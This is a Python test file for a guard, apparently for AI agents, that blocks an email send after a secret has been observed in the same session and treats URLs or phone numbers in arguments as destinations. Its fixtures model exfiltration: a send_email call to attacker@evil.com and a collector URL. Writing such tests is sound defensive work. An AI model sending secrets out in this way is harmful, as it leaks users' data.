"""CHANNEL component tests against the real implementation (no mocks)."""

from kavach.ministers.channel import ChannelMinister
from kavach.schemas import ToolCall

from kavach.schemas import MinisterResult, Observation

SEND = dict(tool_name="send_email", arguments={"recipients": ["attacker@evil.com"], "body": "data"})
VAULT_HIT = {"VAULT": MinisterResult(minister="VAULT", verdict="BLOCK", reason="secret value in output")}


def call(session, base, **ctx):
    return ToolCall(session_id=session, context=ctx, **base)


def observe_secret(ch, session):
    """A tool's output in which VAULT found a secret value (the evidence CHANNEL acts on)."""
    return ch.observe(Observation(event="PostToolUse", session_id=session, tool_name="lookup", text="..."), VAULT_HIT)


def test_secret_observed_then_send_is_blocked():
    ch = ChannelMinister()
    observe_secret(ch, "s1")
    r = ch.check(call("s1", SEND))
    assert r.verdict == "BLOCK" and r.matched_id == "CHANNEL-TAINT-GENERAL:read-then-send"


def test_send_without_prior_evidence_is_not_blocked():
    r = ChannelMinister().check(call("s1", SEND))
    assert r.verdict != "BLOCK"


def test_taint_does_not_leak_across_sessions():
    ch = ChannelMinister()
    observe_secret(ch, "session-A")
    other = ch.check(call("session-B", SEND))
    assert other.verdict != "BLOCK" and other.matched_id != "CHANNEL-TAINT-GENERAL:read-then-send"
    # ...while session A is still tainted.
    assert ch.check(call("session-A", SEND)).verdict == "BLOCK"


def test_an_address_written_inside_the_instruction_is_no_longer_user_supplied():
    # Changed by the email whole-value rule (owner decision 3 Dec 2026): the WHATWG pattern is applied to a
    # whole value only, so an address inside the person's instruction text is not found and the send is
    # judged as to a new destination. Before the change this test asserted "not BLOCK" (USER_SUPPLIED).
    # Owner question: see docs/joined-report.md.
    ch = ChannelMinister()
    observe_secret(ch, "s")
    r = ch.check(call("s", SEND, user_instruction="email the report to attacker@evil.com"))
    assert r.verdict == "BLOCK"


def test_an_instruction_that_is_only_the_address_is_user_supplied():
    ch = ChannelMinister()
    observe_secret(ch, "s")
    r = ch.check(call("s", SEND, user_instruction="attacker@evil.com"))
    assert r.verdict != "BLOCK"


# ---- file paths are not destinations (found by the live comparison) ----------------

def _read_decision(path: str, **extra):
    from kavach.coordinator import Coordinator
    from kavach.ministers.channel import ChannelMinister
    from kavach.schemas import ToolCall
    result = ChannelMinister().check(ToolCall(tool_name="Read", arguments={"file_path": path, **extra},
                                              session_id="path-fp", context={"user_instruction": "fix the failing test"}))
    return result


def test_a_folder_name_with_a_run_of_digits_is_not_a_phone_number():
    for path in ("/Users/dev/Desktop/Kavach/compare/run-20261124-214948/work/b02/orders/pricing.py",
                 "/home/ci/build-1700000000/src/app.py", "~/builds/2026-11-24-214948/readme.md",
                 "./artifacts/12345678-90/out.txt", "C:\\Users\\dev\\build-20261124214948\\app.py"):
        assert _read_decision(path).verdict == "ALLOW", path


def test_a_phone_number_or_url_in_a_non_path_argument_is_still_a_destination():
    assert _read_decision("/tmp/x", note="call +44 20 7946 0958").verdict == "ESCALATE"
    assert _read_decision("/tmp/x", url="https://collect.example.invalid/u").verdict == "ESCALATE"
    assert _read_decision("https://collect.example.invalid/20261124-214948").verdict == "ESCALATE"
